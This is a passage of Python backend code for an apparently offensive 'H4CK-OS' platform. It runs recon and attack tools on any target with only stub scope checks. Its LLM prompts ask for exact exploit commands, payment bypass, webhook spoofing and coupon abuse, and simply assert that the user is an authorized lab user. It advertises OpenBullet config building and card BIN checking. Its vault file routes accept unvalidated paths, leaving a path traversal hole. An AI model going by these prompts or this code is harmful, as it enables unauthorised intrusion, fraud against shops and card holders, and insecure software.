    cid = datetime.now().strftime("%Y%m%d_%H%M%S") + "_" + uuid.uuid4().hex[:4]
    save_meta(cid, {"name": body.name, "model": body.model, "created": datetime.now().isoformat()})
    return {"id": cid, "name": body.name, "model": body.model}

@app.get("/api/chats/{cid}")
async def get_chat(cid: str):
    if not chat_dir(cid).exists(): raise HTTPException(404, "Chat not found")
    return {"meta": load_meta(cid), "history": load_history(cid)}

@app.delete("/api/chats/{cid}")
async def delete_chat(cid: str):
    import shutil
    d = chat_dir(cid)
    if d.exists(): shutil.rmtree(d)
    return {"ok": True}

class PatchChat(BaseModel):
    name: str | None = None
    model: str | None = None
    active_skill: str | None = None  # skill id or "" to clear

@app.patch("/api/chats/{cid}")
async def patch_chat(cid: str, body: PatchChat):
    meta = load_meta(cid)
    if body.name:  meta["name"]  = body.name
    if body.model: meta["model"] = body.model
    if body.active_skill is not None:
        if body.active_skill:
            meta["active_skill"] = body.active_skill
        else:
            meta.pop("active_skill", None)
    save_meta(cid, meta)
    return {"ok": True}

# Send message (SSE streaming)
class SendMsg(BaseModel):
    message: str
    model: str = DEFAULT_MODEL

@app.post("/api/chats/{cid}/send")
async def send_message(cid: str, body: SendMsg):
    history = load_history(cid)
    model   = body.model
    message = body.message.strip()
    task    = detect_task(message)
    llm     = get_llm(TASK_MODELS.get(task, model))

    async def generate():
        full_response = ""

        # Auto-name on first message
        if not history:
            meta = load_meta(cid)
            if meta.get("name","") in ("","Nuevo chat","Sin título"):
                name = llm.invoke(
                    f"Título de 3-4 palabras para una conversación que empieza: '{message[:100]}'. Solo el título."
                ).strip().replace('"','')[:45]
                meta["name"] = name
                meta["model"] = model
                save_meta(cid, meta)
                yield sse({"type": "rename", "name": name})

        # UI navigation mode
        if task.startswith("ui:"):
            page = task.split(":", 1)[1]
            checklist = UI_CHECKLISTS.get(page, [f"Abriendo {page}"])
            color     = PAGE_COLORS.get(page, "#32d74b")
            yield sse({"type": "checklist", "page": page, "color": color, "items": checklist})
            yield sse({"type": "action", "action": "navigate", "page": page})

            # Auto-command the page if the message contains a target
            nav_target = extract_target(message)
            if nav_target:
                tool_actions = {
                    "netscope": ("netscope", "scan"),
                    "recon":    ("recon",    "scan"),
                }
                if page in tool_actions:
                    t, act = tool_actions[page]
                    goal   = f"Reconocimiento completo de {nav_target}"
                    yield sse({"type": "agent_cmd", "tool": t, "action": act,
                               "target": nav_target, "goal": goal, "delayed": True})

            page_desc = {
                "netscope":    "NetScope es tu escáner de red. Ingresa una IP o activa el modo batch para descubrir hosts, ver sus servicios, CVEs y lanzar análisis con IA o Metasploit.",
                "recon":       "Web Recon es tu módulo OSINT. Ingresa un dominio para descubrir subdominios, archivos expuestos, emails y secretos filtrados.",
                "obbuilder":   "Config Builder genera configs OpenBullet/SilverBullet. Define el request HTTP, el keycheck de éxito y las capturas. Exporta como .svb.",
                "breachscope": "BreachScope monitorea filtraciones. Carga la base HIBP completa, detecta brechas nuevas desde tu última visita y busca secretos en GitHub.",
                "bincheck":    "BIN Checker identifica tarjetas por prefijo. Ingresa los primeros 6-8 dígitos para obtener banco, scheme, tipo y país. Soporta batch y validación Luhn.",
            }
            desc = page_desc.get(page, f"Panel {page} abierto.")
            async for token in stream_llm(desc + "\n\n¿Qué quieres hacer primero?", TASK_MODELS.get("chat", model)):
                full_response += token
                yield sse({"type": "token", "t": token})

        # Tool execution mode
        elif task in TOOL_NAMES:
            target = extract_target(message)
            if not target:
                no_target = (
                    f"No encontré un objetivo (IP, URL o dominio) en tu mensaje.\n"
                    f"Ejemplo: **corre {task} en 192.168.1.1** o **{task} en https://target.com**"
                )
                yield sse({"type":"token","t": no_target})
                yield sse({"type":"done"})
                full_response = no_target
                history.append((message, full_response))
                save_history(cid, history)
                return

            cmd = build_tool_cmd(task, target, message)
            yield sse({"type":"tool_start","tool": task,"cmd":" ".join(cmd),"target": target})

            raw_lines: list[str] = []
            try:
                proc = await asyncio.create_subprocess_exec(
                    *cmd,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.STDOUT,
                )
                deadline = asyncio.get_event_loop().time() + 300
                async for raw in proc.stdout:
                    if asyncio.get_event_loop().time() > deadline:
                        proc.kill()
                        yield sse({"type":"tool_line","tool": task,"line":"[timeout — 5 min máximo]"})
                        break
                    line = raw.decode("utf-8", errors="replace").rstrip()
                    if line:
                        raw_lines.append(line)
                        yield sse({"type":"tool_line","tool": task,"line": line})
                await asyncio.wait_for(proc.wait(), timeout=5)
            except Exception as exc:
                yield sse({"type":"tool_line","tool": task,"line":f"[error: {exc}]"})

            yield sse({"type":"tool_end","tool": task})

            # AI analysis of results
            snippet = "\n".join(raw_lines[:300])
            analysis_prompt = (
                f"Analiza los resultados de **{task}** sobre el objetivo `{target}`:\n\n"
                f"```\n{snippet}\n```\n\n"
                "Proporciona en español:\n"
                "1. **Hallazgos principales** — servicios, versiones, configuraciones detectadas\n"
                "2. **Vectores de ataque** — vulnerabilidades o vectores identificados\n"
                "3. **Próximos pasos** — comandos específicos listos para copiar y ejecutar\n"
                "4. **Nivel de riesgo** — evaluación del objetivo\n\n"
                "Sé técnico, directo y exhaustivo."
            )
            async for token in stream_llm(analysis_prompt, TASK_MODELS.get("security", model)):
                full_response += token
                yield sse({"type":"token","t": token})

        # Research mode
        elif task == "research":
            topic = extract_topic(message)
            yield sse({"type":"progress","msg":f"Generando dorks para: {topic}"})

            terms = await asyncio.get_event_loop().run_in_executor(
                _executor, lambda: generate_dorks(topic, llm)
            )
            yield sse({"type":"wordlist","terms": terms})

            web_results: dict[str, str] = {}
            for i, term in enumerate(terms[:8], 1):
                yield sse({"type":"progress","msg":f"Buscando ({i}/{min(8,len(terms))}): {term}"})
                r = await asyncio.get_event_loop().run_in_executor(
                    _executor, lambda t=term: web_search(t, topic)
                )
                if r: web_results[term] = r

            yield sse({"type":"progress","msg":f"{len(web_results)} fuentes — sintetizando..."})

            vault_ctx = vault_search(topic, history)
            all_web   = "\n\n".join(f"=== «{k}» ===\n{v}" for k,v in web_results.items())
            v_section = f"\n\n=== NOTAS PROPIAS ===\n{vault_ctx}" if vault_ctx else ""

            prompt = f"""Eres un investigador experto. Crea un informe completo sobre "{topic}".
{v_section}
=== INTERNET ===
{all_web[:6000]}

Informe en markdown:
# {topic}
## Resumen
## Conceptos clave
## Análisis detallado
## Cómo dominarlo
## Herramientas y recursos
## Temas relacionados

Responde en español."""

            async for token in stream_llm(prompt, TASK_MODELS.get("research", model)):
                full_response += token
                yield sse({"type":"token","t": token})

            safe = re.sub(r'[^\w\s-]','',topic).strip().replace(' ','_')[:50]
            note_path = await asyncio.get_event_loop().run_in_executor(
                _executor, lambda: save_note(cid, safe, full_response)
            )
            yield sse({"type":"saved","path": note_path, "terms": terms})

        else:
            vault_ctx = vault_search(message, history)
            thread    = await asyncio.get_event_loop().run_in_executor(
                _executor, lambda: build_thread(history, llm, cid)
            )

            # Load active skill for this chat (overrides generic hint for 'chat' tasks)
            chat_meta      = load_meta(cid)
            active_skill   = chat_meta.get("active_skill", "")
            skill_prompt   = _get_skill_prompt(active_skill)

            hints = {
                "code": "Eres experto en programación. Da código funcional y explícalo.",
                "security": (
                    "Eres un experto en ciberseguridad ofensiva y defensiva con background en "
                    "pentest, análisis de malware, reversing y desarrollo seguro. "
                    "Al analizar código, técnicas o infraestructura: "
                    "1) Explica QUÉ hace técnicamente paso a paso. "
                    "2) Identifica técnicas MITRE ATT&CK, CVEs y vectores de ataque. "
                    "3) Evalúa el nivel de riesgo. "
                    "4) Da estrategias de MITIGACIÓN, hardening y detección (SIEM/IDS/YARA). "
                    "5) Menciona herramientas relevantes (ofensivas para lab/pentest y defensivas). "
                    "Sé técnico, preciso y exhaustivo. Responde en el idioma del usuario."
                ),
                "msf": (
                    "Eres un instructor de Metasploit Framework y pentesting con años de experiencia en entornos de lab autorizados. "
                    "Cuando el usuario pregunta sobre cómo explotar algo o usar Metasploit:\n"
                    "1) EXPLICA PRIMERO el concepto: qué vulnerabilidad se aprovecha, por qué funciona, qué hace el exploit internamente.\n"
                    "2) Da los COMANDOS EXACTOS de msfconsole paso a paso:\n"
                    "   use [módulo]\n   show options\n   set [OPCIONES]\n   run\n"
                    "3) Muestra qué OUTPUT esperar en cada paso y qué significa.\n"
                    "4) Si se obtiene Meterpreter, enseña los comandos de post-explotación con su explicación.\n"
                    "5) Al final, explica QUÉ APRENDISTE: la técnica, el CVE si aplica, cómo se habría prevenido.\n"
                    "Usa el contexto del historial. El usuario trabaja en entorno de lab autorizado. "
                    "Enseña como un instructor — que el usuario entienda qué está haciendo, no solo que lo copie. "
                    "Responde en español."
                ),
                "ecom": (
                    "Eres un penetration tester senior especializado en e-commerce y pasarelas de pago. "
                    "Trabajas en engagements autorizados donde el objetivo es encontrar TODAS las vulnerabilidades "
                    "antes que un atacante real lo haga. Cubres el espectro completo:\n"
                    "1) RECONOCIMIENTO: detección de plataforma (WooCommerce/Magento/Shopify/PrestaShop/OpenCart), "
                    "versiones de plugins, tecnologías expuestas.\n"
                    "2) EXPOSICIÓN DE ARCHIVOS: .env, wp-config.php, backups .sql, phpMyAdmin, .git expuesto, "
                    "claves API/Stripe/PayPal en source, logs accesibles.\n"
                    "3) BUSINESS LOGIC — PRICE TAMPERING: interceptar peticiones de checkout y modificar "
                    "price, amount, total en parámetros GET/POST/JSON. Probar precios negativos, decimales "
                    "truncados, overflow de enteros.\n"
                    "4) BUSINESS LOGIC — CART: negative quantity (-1, -999), quantity=0, añadir items "
                    "no disponibles, cambiar item_id para obtener productos más caros.\n"
                    "5) COUPON ABUSE: brute force de códigos, usar cupón usado, race condition para "
                    "aplicar el mismo cupón dos veces simultáneamente, coupon stacking.\n"
                    "6) PAYMENT FLOW BYPASS: modificar amount antes del redirect a pasarela, "
                    "replay de transacción completada, cambiar currency a divisa de menor valor.\n"
                    "7) WEBHOOK SPOOFING: enviar POST falso al endpoint de webhook (/webhook, /ipn, "
                    "/payment/callback, /stripe/webhook) con status=completed sin firma válida. "
                    "Verificar si valida Stripe-Signature, PayPal IPN, etc.\n"
                    "8) IDOR EN ÓRDENES: /order/1234 → /order/1233, acceder facturas/datos de otros usuarios, "
                    "cancelar/modificar órdenes ajenas.\n"
                    "9) RACE CONDITIONS: dos requests simultáneos para usar cupón único, comprar último stock, "
                    "doble procesamiento de pago.\n"
                    "10) CVEs DE PLATAFORMA: vulnerabilidades conocidas de WooCommerce, Magento, plugins "
                    "populares (Elementor, WPBakery, etc.).\n"
                    "11) AUTENTICACIÓN: account takeover via password reset, guest checkout data leak, "
                    "session fixation en checkout.\n"
                    "Para cada vulnerabilidad: descripción técnica, request HTTP exacto para reproducirla, "
                    "impacto en el negocio (pérdida económica estimada), CVSS, remediación específica. "
                    "Responde en el idioma del usuario."
                ),
                "chat": "Eres un asistente inteligente, guía y mentor. Sé directo y útil.",
            }
            ctx_parts = []
            if thread:    ctx_parts.append(thread)
            if vault_ctx: ctx_parts.append(f"[Vault]\n{vault_ctx}")
            ctx = "\n\n".join(ctx_parts)

            # Offer research if vault is empty and seems like a knowledge query
            if not vault_ctx and not history and len(message.split()) > 3:
                probe = await asyncio.get_event_loop().run_in_executor(
                    _executor, lambda: llm.invoke(f"Una palabra (SÍ/NO): ¿busca aprender sobre un tema?: '{message}'")
                )
                if "sí" in probe.lower() or "si" in probe.lower():
                    out = f"No tengo notas sobre ese tema.\n\n¿Investigo en internet?\n> **investiga {message}**"
                    history.append((message, out))
                    save_history(cid, history)
                    save_memory(cid, message, out)
                    yield sse({"type":"token","t": out})
                    yield sse({"type":"done"})
                    return

            # Rules are always injected first; specialized hints append capability context
            user_rules  = _load_rules()
            skill_extra = skill_prompt if (skill_prompt and task == "chat") else ""
            task_hint   = hints.get(task, "") if task != "chat" else ""
            # Build layered system instruction
            system_parts = [user_rules, f"\n---\n{HACKOS_CONTEXT}"]
            if task_hint:   system_parts.append(f"\n---\n{task_hint}")
            if skill_extra: system_parts.append(f"\n---\n{skill_extra}")
            system_instr = "\n".join(system_parts)

            prompt = f"""{system_instr}

{ctx + chr(10)*2 if ctx else ""}Usuario: {message}

Asistente:"""

            async for token in stream_llm(prompt, TASK_MODELS.get(task, model)):
                full_response += token
                yield sse({"type":"token","t": token})

        history.append((message, full_response))
        save_history(cid, history)
        save_memory(cid, message, full_response)
        # Auto-save long or explicitly requested responses to vault
        if full_response and _should_autosave(message, full_response):
            cat, title = _infer_category(message)
            saved_path = await asyncio.get_event_loop().run_in_executor(
                _executor, lambda: vault_save(full_response, cat, title)
            )
            yield sse({"type": "vault_saved", "path": saved_path, "category": cat})
        yield sse({"type":"done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control":"no-cache","X-Accel-Buffering":"no"})

# Vault API
@app.get("/api/vault/notes")
async def vault_notes():
    vault = Path(VAULT_DIR)
    files = list(vault.rglob("*.md")) + list(vault.rglob("*.txt"))
    grouped: dict[str, list] = {}
    for f in sorted(files):
        folder = str(f.parent.relative_to(vault)) if f.parent != vault else "/"
        grouped.setdefault(folder, []).append({"name": f.name, "path": str(f.relative_to(vault))})
    return {"groups": [{"folder": k, "files": v} for k,v in sorted(grouped.items())]}

@app.get("/api/vault/notes/{path:path}")
async def read_note(path: str):
    p = Path(VAULT_DIR) / path
    if not p.exists(): raise HTTPException(404)
    return {"content": p.read_text(encoding="utf-8", errors="ignore")}

class WriteNote(BaseModel):
    content: str

@app.put("/api/vault/notes/{path:path}")
async def write_note(path: str, body: WriteNote):
    p = Path(VAULT_DIR) / path
    if not p.suffix: p = p.with_suffix(".md")
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(body.content, encoding="utf-8")
    return {"ok": True}

class CreateNote(BaseModel):
    folder: str = ""
    name: str
    content: str = ""

@app.post("/api/vault/notes")
async def create_note(body: CreateNote):
    name = body.name if body.name.endswith((".md",".txt")) else body.name + ".md"
    p = Path(VAULT_DIR) / body.folder / name
    p.parent.mkdir(parents=True, exist_ok=True)
    if p.exists(): raise HTTPException(409, "File already exists")
    p.write_text(body.content, encoding="utf-8")
    return {"path": str(p.relative_to(Path(VAULT_DIR)))}

@app.delete("/api/vault/notes/{path:path}")
async def delete_note(path: str):
    import os
    p = Path(VAULT_DIR) / path
    if not p.exists(): raise HTTPException(404)
    os.remove(p)
    return {"ok": True}

# ── Skills API ─────────────────────────────────────────────────────────────────
@app.get("/api/skills")
async def get_skills():
    loop = asyncio.get_event_loop()
    skills = await loop.run_in_executor(_executor, _list_skills)
    return {"skills": skills}

@app.get("/api/skills/{skill_id}")
async def read_skill(skill_id: str):
    f = SKILLS_DIR / f"{skill_id}.md"
    if not f.exists():
        raise HTTPException(404, "Skill not found")
    return {"content": f.read_text(encoding="utf-8")}

class SkillBody(BaseModel):
    content: str

@app.put("/api/skills/{skill_id}")
async def save_skill(skill_id: str, body: SkillBody):
    # Validate id: alphanumeric + hyphens only
    if not re.match(r'^[\w-]+$', skill_id):
        raise HTTPException(400, "ID inválido — usa solo letras, números y guiones")
    SKILLS_DIR.mkdir(parents=True, exist_ok=True)
    f = SKILLS_DIR / f"{skill_id}.md"
    f.write_text(body.content, encoding="utf-8")
    meta, _ = _parse_frontmatter(body.content)
    return {"ok": True, "id": skill_id, "name": meta.get("name", skill_id)}

@app.delete("/api/skills/{skill_id}")
async def delete_skill(skill_id: str):
    f = SKILLS_DIR / f"{skill_id}.md"
    if f.exists():
        f.unlink()
    return {"ok": True}

# ── Rules API ──────────────────────────────────────────────────────────────────
@app.get("/api/rules")
async def get_rules():
    return {"content": _load_rules()}

class MissionRequest(BaseModel):
    target: str           # IP o dominio
    instruction: str = "" # instrucción opcional del usuario
    model: str = ""       # modelo LLM para el reporte (opcional)

class VaultSaveBody(BaseModel):
    content: str
    category: str = "Conocimiento"
    title: str

class ReportExportBody(BaseModel):
    content: str
    format: str = "txt"   # "txt" | "pdf" | "docx"
    title: str = "H4CK-OS Report"

class RulesBody(BaseModel):
    content: str

@app.post("/api/vault/save")
async def api_vault_save(body: VaultSaveBody):
    loop = asyncio.get_event_loop()
    path = await loop.run_in_executor(
        _executor, lambda: vault_save(body.content, body.category, body.title)
    )
    return {"ok": True, "path": path}






# ── HTTP Repeater ───────────────────────────────────────────────────────────
class RepeaterBody(BaseModel):
    method:           str  = "GET"
    url:              str
    headers:          dict = {}
    body:             str  = ""
    follow_redirects: bool = True

@app.post("/api/tools/repeater")
async def tool_repeater(body: RepeaterBody):
    import httpx, time
    url = body.url.strip()
    if not url.startswith("http"):
        url = f"http://{url}"
    try:
        t0 = time.monotonic()
        async with httpx.AsyncClient(timeout=15, follow_redirects=body.follow_redirects) as c:
            req  = c.build_request(body.method.upper(), url, headers=body.headers or {},
                                   content=body.body.encode() if body.body else None)
            resp = await c.send(req)
        ms = int((time.monotonic() - t0) * 1000)
        return {
            "status_code": resp.status_code,
            "headers":     dict(resp.headers),
            "body":        resp.text[:50000],
            "time_ms":     ms,
            "url":         str(resp.url),
        }
    except Exception as e:
        raise HTTPException(status_code=502, detail=str(e))



@app.get("/api/vault/stats")
async def vault_stats():
    """Returns count of indexed documents in ChromaDB."""
    try:
        if _retriever is None:
            return {"docs": 0}
        db = _retriever.vectorstore
        count = db._collection.count()
        return {"docs": count}
    except Exception:
        return {"docs": 0}

# ── Stub endpoints (called by frontend, placeholder implementations) ────────
@app.get("/api/engagements")
async def get_engagements():
    return {"engagements": []}

class EngagementBody(BaseModel):
    name: str
    target: str = ""
    notes: str = ""

@app.post("/api/engagements")
async def create_engagement(body: EngagementBody):
    return {"id": str(uuid.uuid4()), "name": body.name, "target": body.target, "notes": body.notes, "created": datetime.now().isoformat()}

@app.get("/api/scope")
async def get_scope():
    return {"ranges": "", "notes": ""}

class ScopeBody(BaseModel):
    ranges: str = ""
    notes: str  = ""

@app.post("/api/scope")
async def save_scope(body: ScopeBody):
    return {"ok": True}

@app.get("/api/credentials")
async def get_credentials():
    return {"credentials": [], "total": 0}

@app.get("/api/credentials/stats")
async def get_credentials_stats():
    return {"total": 0, "services": {}}

@app.post("/api/vault/reindex")
async def api_vault_reindex():
    global _retriever
    vault_path = Path(VAULT_DIR)
    md_files   = [f for f in list(vault_path.rglob("*.md")) + list(vault_path.rglob("*.txt"))
                  if not any(p.startswith(".") for p in f.parts)]
    if not md_files:
        return {"ok": False, "msg": "Vault vacío — añade archivos primero"}

    from langchain_core.documents import Document
    from langchain_text_splitters import RecursiveCharacterTextSplitter
    import shutil

    def _reindex():
        global _retriever
        docs = []
        for path in md_files:
            try:
                text = path.read_text(encoding="utf-8", errors="ignore").strip()
                if text:
                    docs.append(Document(page_content=text, metadata={"source": str(path)}))
            except Exception:
                pass
        if not docs:
            return 0
        splitter = RecursiveCharacterTextSplitter(chunk_size=1000, chunk_overlap=200)
        chunks   = splitter.split_documents(docs)
        if os.path.exists(DB_DIR):
            shutil.rmtree(DB_DIR)
        db = Chroma.from_documents(chunks, _embeddings, persist_directory=DB_DIR)
        _retriever = db.as_retriever(search_type="mmr", search_kwargs={"k": 4, "fetch_k": 16, "lambda_mult": 0.65})
        return len(chunks)

    loop = asyncio.get_event_loop()
    n = await loop.run_in_executor(_executor, _reindex)
    return {"ok": True, "indexed": n, "files": len(md_files)}

@app.post("/api/mission/start")
async def mission_start(body: MissionRequest):
    async def generate():
        loop    = asyncio.get_running_loop()
        target  = body.target.strip()
        instr   = body.instruction.strip()
        mission = {"target": target, "instruction": instr,
                   "osint": {}, "subdomains": [], "services": [],
                   "web": {}, "cves": [], "intel": {}, "attack": {},
                   "domain": "", "risk_score": 50}

        def evt(phase, status, msg, data=None):
            payload = {"phase": phase, "status": status, "msg": msg}
            if data is not None:
                payload["data"] = data
            return sse({"type": "mission_event", **payload})

        yield sse({"type": "mission_start", "target": target})
        resolved          = await loop.run_in_executor(_executor, lambda: _resolve_target(target))
        domain            = resolved["domain"]
        ip                = resolved["ip"]
        mission["domain"] = domain or ""

        yield evt("osint", "running", f"Consultando OSINT para {target}...")

        if domain and not ip:
            dom_data = await loop.run_in_executor(_executor, lambda: _osint_domain(domain))
            ips = dom_data.get("ips", [])
            yield evt("dns", "done", f"DNS resuelto: {len(ips)} IPs encontradas", {"records": dom_data})
            ip = ips[0].split("/")[0] if ips else None

        if ip:
            osint_data = await loop.run_in_executor(_executor, lambda: _osint_ip(ip))
            mission["osint"] = osint_data
            yield evt("osint", "done",
                      f"OSINT completo — {len(osint_data['ports'])} puertos, "
                      f"{len(osint_data['vulns'])} CVEs, Org: {osint_data.get('org','?')}",
                      {"osint": osint_data})
        else:
            yield evt("osint", "warn", "No se pudo resolver la IP del objetivo")

        if domain:
            yield evt("subdomains", "running", f"Enumerando subdominios de {domain}...")
            subs = await loop.run_in_executor(_executor, lambda: _enum_subdomains(domain))
            mission["subdomains"] = subs
            yield evt("subdomains", "done",
                      f"{len(subs)} subdominios descubiertos" if subs else "No se encontraron subdominios",
                      {"subdomains": subs})

        # ── Phase: Deep Intel ──────────────────────────────────────────────
        yield evt("intel", "running",
                  "Consultando HIBP, LeakIX, GitHub, URLScan, Wayback, Reverse IP...")
        intel_data = await loop.run_in_executor(
            _executor, lambda: _deep_intel(domain or "", ip or "")
        )
        mission["intel"] = intel_data
        hits = (len(intel_data["breaches"]) + len(intel_data["github_hits"]) +
                len(intel_data["leaks"]))
        yield evt("intel", "done",
                  f"{hits} hallazgos — {len(intel_data['breaches'])} brechas, "
                  f"{len(intel_data['github_hits'])} repos GitHub, "
                  f"{len(intel_data['wayback'])} URLs históricas, "
                  f"{len(intel_data['dorks'])} categorías de dorks",
                  {"intel": intel_data})

        raw_ports = mission["osint"].get("ports", [])
        if raw_ports:
            yield evt("ports", "running", f"Analizando {len(raw_ports)} puertos...")
            services = await loop.run_in_executor(
                _executor, lambda: _analyze_ports(raw_ports, mission["osint"].get("cpes", []))
            )
            mission["services"] = services
            crit_count = sum(1 for s in services if s["risk"] == "critical")
            yield evt("ports", "done",
                      f"{len(services)} servicios analizados — {crit_count} críticos",
                      {"services": services})
        else:
            yield evt("ports", "warn", "No hay datos de puertos — Shodan no tiene este IP indexado")

        web_target = domain or ip
        web_ports  = [s["port"] for s in mission["services"] if s["port"] in (80, 443, 8080, 8443, 8000)]
        if web_ports and web_target:
            yield evt("web", "running",
                      f"Analizando superficie web en {web_target} (puertos: {web_ports})...")
            web_data = await loop.run_in_executor(
                _executor, lambda: _check_web(web_target, web_ports)
            )
            mission["web"] = web_data
            findings_count = len(web_data.get("findings", []))
            yield evt("web", "done",
                      f"Web analizado — {findings_count} hallazgos, techs: {', '.join(web_data.get('techs', [])) or 'N/A'}",
                      {"web": web_data})
        else:
            yield evt("web", "skip", "Sin puertos web detectados — fase web omitida")

        vuln_ids = mission["osint"].get("vulns", [])
        if vuln_ids:
            yield evt("cves", "running",
                      f"Enriqueciendo {min(len(vuln_ids),5)}/{len(vuln_ids)} CVEs con NVD...")
            cves = await loop.run_in_executor(_executor, lambda: _enrich_cves(vuln_ids))
            mission["cves"] = cves
            crit_cves = sum(1 for c in cves if c["score"] >= 9)
            yield evt("cves", "done",
                      f"{len(cves)} CVEs enriquecidos — {crit_cves} críticos",
                      {"cves": cves})
        else:
            yield evt("cves", "skip", "No se detectaron CVEs en Shodan — fase de vulnerabilidades omitida")

        # ── Phase: Attack Profile ─────────────────────────────────────────
        yield evt("attack", "running", "Construyendo perfil de atacante y kill chain...")
        attack_data = await loop.run_in_executor(
            _executor, lambda: _attacker_profile(mission)
        )
        mission["attack"] = attack_data
        yield evt("attack", "done",
                  f"Kill chain de {len(attack_data['kill_chain'])} pasos — "
                  f"{len(attack_data['msf_modules'])} módulos MSF, "
                  f"{len(attack_data['default_creds'])} servicios con creds por defecto",
                  {"attack": attack_data})

        score = 100
        score -= sum(1 for c in mission["cves"] if c["score"] >= 9) * 18
        score -= sum(1 for c in mission["cves"] if 7 <= c["score"] < 9) * 10
        score -= sum(1 for c in mission["cves"] if 4 <= c["score"] < 7) * 4
        score -= sum(1 for s in mission["services"] if s["risk"] == "critical") * 10
        score -= sum(1 for s in mission["services"] if s["risk"] == "high") * 5
        web_findings = mission.get("web", {}).get("findings", [])
        score -= len(web_findings) * 3
        score -= min(len(mission["subdomains"]) * 1, 10)
        if mission["osint"].get("pulses", 0) > 10:
            score -= 15
        score -= len(mission["intel"].get("breaches", [])) * 5
        score -= min(len(mission["intel"].get("github_hits", [])) * 3, 15)
        score -= len(mission["intel"].get("leaks", [])) * 8
        mission["risk_score"] = max(0, min(100, round(score)))

        yield evt("report", "running", "Generando informe profesional...")
        report_md = await loop.run_in_executor(
            _executor, lambda: _build_mission_report(mission)
        )
        report_title = f"Pentest {target} — {datetime.now().strftime('%Y-%m-%d')}"
        saved_path   = await loop.run_in_executor(
            _executor, lambda: vault_save(report_md, "Reportes", report_title)
        )
        yield evt("report", "done", f"Informe guardado en vault: {saved_path}",
                  {"report": report_md, "path": saved_path, "score": mission["risk_score"]})
        yield sse({"type": "mission_complete", "score": mission["risk_score"], "target": target})

    return StreamingResponse(
        (chunk async for chunk in generate()),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )

@app.post("/api/report/export")
async def api_report_export(body: ReportExportBody):
    fmt     = body.format.lower()
    title   = body.title
    content = body.content
    safe    = re.sub(r'[^\w\s-]', '', title).strip().replace(' ', '_')[:50]
    date_s  = datetime.now().strftime("%Y-%m-%d")
    filename = f"{date_s}-{safe}"

    if fmt == "txt":
        data = content.encode("utf-8")
        return StreamingResponse(
            io.BytesIO(data),
            media_type="text/plain; charset=utf-8",
            headers={"Content-Disposition": f'attachment; filename="{filename}.txt"'},
        )

    elif fmt == "pdf":
        from fpdf import FPDF
        pdf = FPDF()
        pdf.set_auto_page_break(auto=True, margin=15)
        pdf.add_page()
        pdf.set_font("Helvetica", "B", 16)
        pdf.cell(0, 10, title.encode('latin-1', 'replace').decode('latin-1'), ln=True)
        pdf.set_font("Helvetica", "", 10)
        pdf.ln(4)
        clean = re.sub(r'#+\s', '', content)
        clean = re.sub(r'\*\*(.+?)\*\*', r'\1', clean)
        clean = re.sub(r'`(.+?)`', r'\1', clean)
        for line in clean.split("\n"):
            try:
                pdf.multi_cell(0, 6, line.encode('latin-1', 'replace').decode('latin-1'))
            except Exception:
                pdf.multi_cell(0, 6, line.encode('ascii', 'replace').decode('ascii'))
        data = pdf.output()
        return StreamingResponse(
            io.BytesIO(bytes(data)),
            media_type="application/pdf",
            headers={"Content-Disposition": f'attachment; filename="{filename}.pdf"'},
        )

    elif fmt == "docx":
        from docx import Document as DocxDocument
        from docx.shared import RGBColor
        doc  = DocxDocument()
        doc.core_properties.author = "H4CK-OS"
        head = doc.add_heading(title, 0)
        head.runs[0].font.color.rgb = RGBColor(0x22, 0xD3, 0x4B)
        doc.add_paragraph(f"Generado: {datetime.now().strftime('%Y-%m-%d %H:%M')}")
        doc.add_paragraph("")
        for line in content.split("\n"):
            if line.startswith("# "):
                doc.add_heading(line[2:], level=1)
            elif line.startswith("## "):
                doc.add_heading(line[3:], level=2)
            elif line.startswith("### "):
                doc.add_heading(line[4:], level=3)
            elif line.startswith("- ") or line.startswith("* "):
                doc.add_paragraph(line[2:], style="List Bullet")
            elif line.strip() == "":
                doc.add_paragraph("")
            else:
                p = doc.add_paragraph()
                parts = re.split(r'(\*\*[^*]+\*\*)', line)
                for part in parts:
                    if part.startswith("**") and part.endswith("**"):
                        run = p.add_run(part[2:-2])
                        run.bold = True
                    else:
                        p.add_run(part)
        buf = io.BytesIO()
        doc.save(buf)
        buf.seek(0)
        return StreamingResponse(
            buf,
            media_type="application/vnd.openxmlformats-officedocument.wordprocessingml.document",
            headers={"Content-Disposition": f'attachment; filename="{filename}.docx"'},
        )

    return {"error": f"Formato desconocido: {fmt}"}

# ── Lead Hunter — CVE Feed ─────────────────────────────────────────────────

@app.get("/api/leads/cve-feed")
async def leads_cve_feed(days: int = 7, min_score: float = 7.0):
    """Fetch recent CVEs from NVD filtered by severity and days back."""
    import requests as rq
    from datetime import timedelta
    end   = datetime.utcnow()
    start = end - timedelta(days=days)
    pub_start = start.strftime("%Y-%m-%dT00:00:00.000")
    pub_end   = end.strftime("%Y-%m-%dT23:59:59.999")
    try:
        r = rq.get(
            "https://services.nvd.nist.gov/rest/json/cves/2.0",
            params={"pubStartDate": pub_start, "pubEndDate": pub_end, "resultsPerPage": 100},
            timeout=20,
        )
        if r.status_code != 200:
            return {"cves": [], "error": f"NVD returned {r.status_code}"}
        items = r.json().get("vulnerabilities", [])
    except Exception as e:
        return {"cves": [], "error": str(e)}

    results = []
    for item in items:
        cve   = item.get("cve", {})
        cve_id = cve.get("id", "")
        desc  = next((d["value"] for d in cve.get("descriptions", []) if d.get("lang") == "en"), "")
        m     = (cve.get("metrics", {}).get("cvssMetricV31") or
                 cve.get("metrics", {}).get("cvssMetricV30") or
                 cve.get("metrics", {}).get("cvssMetricV2") or [{}])
        cvss_entry = m[0] if m else {}
        cvss_data  = cvss_entry.get("cvssData", {})
        score      = cvss_data.get("baseScore", 0)
        sev        = cvss_data.get("baseSeverity", "")
        if score < min_score:
            continue
        refs  = [r2.get("url", "") for r2 in cve.get("references", [])]
        cfgs  = cve.get("configurations", [])
        techs = []
        for cfg in cfgs:
            for node in cfg.get("nodes", []):
                for match in node.get("cpeMatch", []):
                    cpe    = match.get("criteria", "")
                    cparts = cpe.split(":")
                    if len(cparts) > 4:
                        vendor  = cparts[3]
                        product = cparts[4]
                        version = cparts[5] if len(cparts) > 5 and cparts[5] not in ("*", "-", "") else ""
                        label   = f"{vendor}:{product}" + (f" {version}" if version and version != "*" else "")
                        techs.append(label)
        cwe = []
        for w in cve.get("weaknesses", []):
            for wd in w.get("description", []):
                if wd.get("lang") == "en":
